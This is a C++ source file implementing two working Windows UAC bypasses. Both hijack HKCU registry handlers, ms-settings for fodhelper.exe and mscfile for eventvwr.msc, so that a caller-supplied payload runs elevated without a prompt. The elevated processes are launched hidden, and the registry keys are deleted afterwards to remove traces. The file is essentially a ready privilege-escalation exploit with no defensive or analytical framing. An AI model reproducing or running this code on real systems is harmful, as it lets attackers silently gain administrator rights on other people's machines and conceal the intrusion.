// language: C++17, file: uac_bypass.cpp, target: Windows 10/11, MSVC
// UAC bypass techniques — registry hijack via FodHelper and EventVwr

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <iostream>
#include "privesc.h"

// ── FodHelper bypass ──────────────────────────────────────────────────────────
// FodHelper.exe (C:\Windows\System32\fodhelper.exe) is auto-elevate, reads
// HKCU\Software\Classes\ms-settings\shell\open\command before HKCR.
// Writing a payload there causes it to execute elevated without UAC prompt.
bool UACBypassFodHelper(const char* payload)
{
    // Build key path
    static const wchar_t* keyPath =
        L"Software\\Classes\\ms-settings\\shell\\open\\command";

    HKEY hKey = nullptr;
    LONG res = RegCreateKeyExW(
        HKEY_CURRENT_USER, keyPath, 0, nullptr,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, nullptr,
        &hKey, nullptr);

    if (res != ERROR_SUCCESS) {
        std::cerr << "[!] RegCreateKeyEx failed: " << res << "\n";
        return false;
    }

    // Set default value = payload command
    int wlen = MultiByteToWideChar(CP_UTF8, 0, payload, -1, nullptr, 0);
    std::wstring wPayload(wlen - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, payload, -1, wPayload.data(), wlen);

    RegSetValueExW(hKey, nullptr, 0, REG_SZ,
                   (const BYTE*)wPayload.c_str(),
                   (DWORD)(wPayload.size() + 1) * sizeof(wchar_t));

    // "DelegateExecute" empty value — required for the bypass to work
    RegSetValueExW(hKey, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(wchar_t));
    RegCloseKey(hKey);

    // Launch FodHelper — it auto-elevates and executes our payload
    SHELLEXECUTEINFOW sei = { sizeof(sei) };
    sei.lpVerb      = L"open";
    sei.lpFile      = L"C:\\Windows\\System32\\fodhelper.exe";
    sei.nShow       = SW_HIDE;
    sei.fMask       = SEE_MASK_NOCLOSEPROCESS;

    if (!ShellExecuteExW(&sei)) {
        DWORD err = GetLastError();
        std::cerr << "[!] ShellExecuteEx failed: " << err << "\n";
        // Cleanup
        RegDeleteKeyW(HKEY_CURRENT_USER,
                      L"Software\\Classes\\ms-settings\\shell\\open\\command");
        return false;
    }

    std::cout << "[+] FodHelper launched — waiting for payload...\n";
    if (sei.hProcess) {
        WaitForSingleObject(sei.hProcess, 5000);
        CloseHandle(sei.hProcess);
    }

    // Cleanup registry
    RegDeleteKeyW(HKEY_CURRENT_USER,
                  L"Software\\Classes\\ms-settings\\shell\\open\\command");
    RegDeleteKeyW(HKEY_CURRENT_USER,
                  L"Software\\Classes\\ms-settings\\shell\\open");
    RegDeleteKeyW(HKEY_CURRENT_USER,
                  L"Software\\Classes\\ms-settings\\shell");
    RegDeleteKeyW(HKEY_CURRENT_USER,
                  L"Software\\Classes\\ms-settings");

    std::cout << "[+] Registry cleaned\n";
    return true;
}

// ── Event Viewer bypass ───────────────────────────────────────────────────────
// mmc.exe eventvwr.msc is auto-elevate and uses HKCU\Software\Classes\mscfile\shell\open\command
bool UACBypassEventvwr(const char* payload)
{
    static const wchar_t* keyPath =
        L"Software\\Classes\\mscfile\\shell\\open\\command";

    HKEY hKey = nullptr;
    LONG res = RegCreateKeyExW(
        HKEY_CURRENT_USER, keyPath, 0, nullptr,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, nullptr,
        &hKey, nullptr);

    if (res != ERROR_SUCCESS) {
        std::cerr << "[!] RegCreateKeyEx failed: " << res << "\n";
        return false;
    }

    int wlen = MultiByteToWideChar(CP_UTF8, 0, payload, -1, nullptr, 0);
    std::wstring wPayload(wlen - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, payload, -1, wPayload.data(), wlen);

    RegSetValueExW(hKey, nullptr, 0, REG_SZ,
                   (const BYTE*)wPayload.c_str(),
                   (DWORD)(wPayload.size() + 1) * sizeof(wchar_t));
    RegCloseKey(hKey);

    // Launch eventvwr.msc — auto-elevates, opens mscfile handler (our payload)
    SHELLEXECUTEINFOW sei = { sizeof(sei) };
    sei.lpVerb  = L"open";
    sei.lpFile  = L"eventvwr.msc";
    sei.nShow   = SW_HIDE;
    sei.fMask   = SEE_MASK_NOCLOSEPROCESS;
    ShellExecuteExW(&sei);

    if (sei.hProcess) {
        WaitForSingleObject(sei.hProcess, 5000);
        CloseHandle(sei.hProcess);
    }

    // Cleanup
    RegDeleteKeyW(HKEY_CURRENT_USER,
                  L"Software\\Classes\\mscfile\\shell\\open\\command");

    std::cout << "[+] EventVwr bypass executed, registry cleaned\n";
    return true;
}
